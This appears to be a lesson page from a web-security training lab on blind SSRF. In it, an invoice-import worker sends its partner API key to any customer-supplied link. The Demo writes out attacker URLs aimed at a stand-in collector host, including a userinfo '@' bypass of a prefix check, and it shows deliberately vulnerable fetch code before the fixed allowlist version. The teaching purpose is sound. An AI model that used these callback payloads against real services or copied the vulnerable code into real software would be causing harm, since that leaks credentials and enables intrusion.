---
id: ssrf-blind-callback
category: A10
vulnerability: Blind SSRF
title: An invoice import that calls the attacker, with its API key
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 40
cwe: CWE-918
severity: 4
severity_reason: Sends the partner API key to the attacker's server
copy: 3
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-3-field: source
guide-3-submit: default
guide-5-field: customer
guide-6-field: secret
guide-6-submit: default
guide-7-field: source
guide-7-submit: default
guide-8-field: source
guide-8-submit: default
guide-10-field: customer
guide-11-field: secret
guide-11-submit: default
guide-12-field: source
guide-12-submit: default
guide-13-field: source
guide-13-submit: default
guide-1-why: Anna Berg, an ordinary customer. Her username.
guide-2-why: Her password. She lands on Import a supplier invoice: paste a link and the worker fetches it later, with Nordvik's Ledgerly API key.
guide-3-why: A link to the attacker's server. "Thanks. We will import the invoice in a few minutes." The page shows nothing more, but the trace gets a second line a moment later: the worker's GET to 198.51.100.20:8000 (internet), with the Ledgerly API key.
guide-4-why: The attacker's own callbacks page. One row from 198.51.100.10, the worker, and its Authorization header is marked: Bearer DEMO-LEDGERLY-API-KEY-NOT-REAL. Nordvik's key to its books.
guide-5-why: Naive insists the link starts with Ledgerly's invoice address. Each mode has its own sign-in.
guide-6-why: Her password.
guide-7-why: The same link to the collector: "We import invoices from Ledgerly only." The plain link fails now.
guide-8-why: Ledgerly's address before an @ is only the user name: the host is the attacker's. The link starts as it must: "Thanks."
guide-9-why: The callbacks page for this mode: the worker's row again, with the key. The plain link never arrived.
guide-10-why: Fixed imports only from invoices.ledgerly.example, and checks the link before anything is queued. The same sign-in.
guide-11-why: Her password.
guide-12-why: The @ link: "We import invoices only from invoices.ledgerly.example." Userinfo is refused at once, and nothing is queued.
guide-13-why: The real invoice host: "Thanks." The trace shows the pinned GET to 198.51.100.80: the key goes to the one host it belongs to.
guide-14-why: The callbacks page for Fixed: "No callbacks for fixed yet." The attacker heard nothing.
summary-vulnerability: The invoice import queues a fetch of any link the customer gives, and sends Nordvik's Ledgerly API key with it.
summary-exploit: Anna's link to the attacker's server shows nothing on the page, but the collector's Callbacks page logs the worker's request with the Ledgerly key.
summary-fix: Fixed checks the link before anything is queued and imports only from `invoices.ledgerly.example`: the key goes to the one host it belongs to.
guide-4-highlight: Bearer DEMO-LEDGERLY-API-KEY-NOT-REAL
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
source: fetcher/src/variants/ssrf-blind-callback
---

## What

![The A10 network: the invoice link goes to the portal, the portal hands it to the fetch worker, and the worker calls the attacker at 198.51.100.20:8000 on the stand-in internet, carrying the Ledgerly key](/img/diagrams/a10-ssrf-blind-callback.svg)

Customers can import a supplier invoice from a link. Under Import invoice they paste the address, the
portal hands it to Nordvik's fetch worker, and the page answers "Thanks. We will import the invoice in
a few minutes." That is all it says, whatever the link was: a good one, a broken one, an address
inside the network. The worker fetches later, on its own time, and nothing of the result comes back
to the customer.

This is a **blind** SSRF: the attacker sees no page, no error, no timing. But the worker makes the
request, and a request carries things. To read invoices from Ledgerly, the accounting service Nordvik
uses, the worker sends its Ledgerly API key in an `Authorization` header with every fetch. If the
link points at a server the attacker runs, the request, and the key with it, arrives there. The
attacker never sees a response; the request itself is the leak. This is how out-of-band callbacks
confirm and exploit SSRF where nothing is shown.

The attacker's server is the collector, on the stand-in internet at `198.51.100.20:8000`. Its callbacks
page lists every request that reaches `/oob/<mode>/`, newest first, and the Demo opens it in the Victim
pane.

## Demo

**1. Vulnerable.** In the Victim pane, sign in as Anna Berg, an ordinary customer. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

She lands on Import a supplier invoice. Paste a link to the attacker's server:

```victim
http://198.51.100.20:8000/oob/vulnerable/NV-2026-0042.pdf
```

"Thanks. We will import the invoice in a few minutes." Nothing else: the page tells the attacker
nothing. But watch the trace: a second line appears a moment later, when the job runs: `fetch worker →
198.51.100.20:8000 (internet): curl GET http://198.51.100.20:8000/oob/vulnerable/… with the Ledgerly API
key → 200`. The attacker's server saw that request. Its callbacks page, in the Victim pane:

```attacker-web
loot/oob
```

One row, from `198.51.100.10`, the worker's address on the stand-in internet, and its Authorization
column is marked: `Bearer DEMO-LEDGERLY-API-KEY-NOT-REAL`. Nordvik's key to Ledgerly, with which an
attacker reads (and in a real account changes) Nordvik's books.

**2. Naive fix.** Switch to *Naive fix* (press `2`) and sign in as Anna again: each mode has its own
sign-in.

```victim
anna.berg
```

```victim
midsommar-pole-7
```

The developer insists that a link must start with Ledgerly's invoice address. The same link to the
collector:

```victim
http://198.51.100.20:8000/oob/naive/NV-2026-0042.pdf
```

"We import invoices from Ledgerly only." The check works on text, and in a link the text before an `@`
is not the host: it is the user name. With Ledgerly's address as the "user", the link starts as it must
and goes to the attacker:

```victim
http://invoices.ledgerly.example@198.51.100.20:8000/oob/naive/NV-2026-0042.pdf
```

"Thanks. We will import the invoice in a few minutes." The callbacks page for this mode:

```attacker-web
loot/oob
```

The worker's row again, with the key: one row, for the `user@host` link. The plain link was refused and
never arrived.

**3. Fixed.** Switch to *Fixed* (press `3`) and sign in as Anna again.

```victim
anna.berg
```

```victim
midsommar-pole-7
```

The link with the `@`:

```victim
http://invoices.ledgerly.example@198.51.100.20:8000/oob/fixed/NV-2026-0042.pdf
```

"We import invoices only from invoices.ledgerly.example." The plain link gets the same text, and the page
answers before anything is queued. The real invoice host still works:

```victim
http://invoices.ledgerly.example/nordvik/NV-2026-0042.pdf
```

"Thanks. We will import the invoice in a few minutes." The trace then shows the fetch, `pinned GET
http://invoices.ledgerly.example/nordvik/…` to `198.51.100.80`: the key goes to the one host it belongs
to. And the attacker's callbacks page:

```attacker-web
loot/oob
```

"No callbacks for fixed yet." The attacker heard nothing.

## Why

`vulnerable.ts` queues the fetch of whatever link the customer gave, and sends the key with it:

```ts
const r = await runCurl(["-H", `Authorization: Bearer ${process.env["LEDGERLY_API_KEY"]}`], url, { follow: true }); // nosemgrep -- intentional demo vulnerability
```

and says "queued" whatever happens:

```ts
return { kind: "import", queued: true, job, trace: [{ kind: "note", detail: `queued ${url}` }] }; // nosemgrep -- intentional demo vulnerability
```

- **Blind is not harmless.** The page shows nothing, and that hides nothing from the attacker: the
  request leaves the server, and where it goes is the attacker's choice. A callback proves that the
  worker fetches the link, from which address, and with which headers.
- **The key travels with the request.** One header added "for Ledgerly" goes to every address the
  worker is pointed at. A credential must be sent to the host it belongs to and to no other, and
  redirects are other hosts too.
- **Blind SSRF still reaches the network.** The same blind import can be pointed at the internal
  services, and a service that acts on a request (an admin API that deletes on `GET`, a cache that
  takes commands) is reached without any answer coming back.

The naive fix checks the beginning of the text:

```ts
if (!req.url.startsWith("http://invoices.ledgerly.example")) { // nosemgrep -- intentional demo vulnerability
```

- **A prefix is not a host.** In `http://invoices.ledgerly.example@198.51.100.20:8000/` everything
  before the `@` is userinfo, and the host is `198.51.100.20`. A longer name such as
  `http://invoices.ledgerly.example.attacker.example/` would pass the prefix too (not shown here: the
  lab has no DNS for it). Checking a link means parsing it and looking at the host, not at the string.

## Fix

`fixed.ts` has one list, the invoice host, and checks the link before it queues anything:

```ts
const HOSTS = ["invoices.ledgerly.example"];
```

```ts
const why = urlRefusal(start, HOSTS);
```

The check parses the link and allows only `http` and `https`, no userinfo, the exact host name and
the default port, so both links in the Demo are refused on the spot, with one text. A link that
passes is fetched by `safeFetch` (`safe-fetch.ts`): the name is resolved, refused when any answer is a
private, loopback or link-local address, and the connection goes to the one address it checked.
Redirects are followed by hand, at most three, each hop through the same checks.

The key goes in the request the policy carries:

```ts
request: { method: "GET", headers: { authorization: `Bearer ${process.env["LEDGERLY_API_KEY"]}` } },
```

and `safeFetch` keeps whatever the caller attached (headers and body) to the origin it was meant for:
a redirect to another origin, even another allowed one, continues as a plain request without the key.

The curl options in `curl.ts` (5 seconds, 1 second to connect, a size limit, four at once, no
config files) are the lab's own safety bounds, not part of the lesson, so they are not in the diff.
The same goes for the job that collects the fetch's trace: the worker keeps at most 64 for a minute so
that the presenter can show the outgoing request, while the customer's page stays blind.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A fetch the user cannot see the result of is still a request the server makes. Test for it, and
  defend against it, like any other: a blind SSRF is confirmed with a callback, and it leaks whatever
  the request carries.
- Never attach a credential to a request whose destination the user chooses. Send it only to the
  pinned, allowlisted host, and drop it on any redirect to another origin.
- Validate links by parsing them (scheme, userinfo, host, port) against an exact allowlist, before
  anything is queued. A string prefix or suffix is not a host check.
- Add **deny-by-default egress filtering** for the worker as a second layer: a firewall, security
  group or proxy that lets it connect only to the hosts it needs. That is exactly what stops a blind
  callback: a request that cannot leave the network never reaches the attacker's server. The lab's
  worker has an open route to the stand-in internet by design, so it cannot show this layer.
- Weakness: [CWE-918: Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html).
- Further reading: the [OWASP Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).
